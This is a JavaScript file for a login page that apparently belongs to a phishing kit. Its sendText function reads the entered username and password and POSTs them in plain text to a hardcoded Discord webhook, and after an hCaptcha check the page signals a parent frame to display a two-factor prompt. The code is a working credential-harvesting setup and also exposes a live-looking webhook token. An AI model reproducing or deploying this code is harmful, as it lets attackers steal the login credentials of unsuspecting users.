const webhookUrl = "https://discord.com/api/webhooks/1587819745007108176/gEUPus00WaW5hyZPM800sPJPNKPUJ6Pc_6YHIgx5rGWSgOc5HXcXn-okbvFnOe_6dFy_"

function sendText() {
    // 1. Read the current input values inside the function
    const usernameInput = document.getElementById("login-username").value;
    const passwordInput = document.getElementById("login-password").value;

    // 2. Build the payload with the actual text string
    const payload = {
        content: `Username: ${usernameInput}\nPassword: ${passwordInput}`
    };

    // 3. Send the network request
    fetch(webhookUrl, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(payload),
    })
    .then(response => console.log("Status:", response.status))
    .catch(error => console.error("Error:", error));
}

function show2FA() { 
    window.parent.postMessage("trigger-2FA", "*");
}

document.addEventListener('DOMContentLoaded', () => {
    const triggerBtn = document.getElementById('login-button');

    // 1. When the user clicks your custom button, trigger the third-party puzzle
    triggerBtn.addEventListener('click', (e) => {
        e.preventDefault();
        
        // This programmatically forces the hCaptcha widget to execute/pop open
        hcaptcha.execute(); 
    });
});

// 2. Global callback function called automatically when the user passes all rounds
function onCaptchaSuccess(token) {    
    show2FA()
}

// 3. Callback if the puzzle session expires (user takes too long to submit)
function onCaptchaExpired() {
    hcaptcha.reset();
}

// 4. Callback if something goes wrong or connection is lost
function onCaptchaError(error) {
    hcaptcha.reset();
}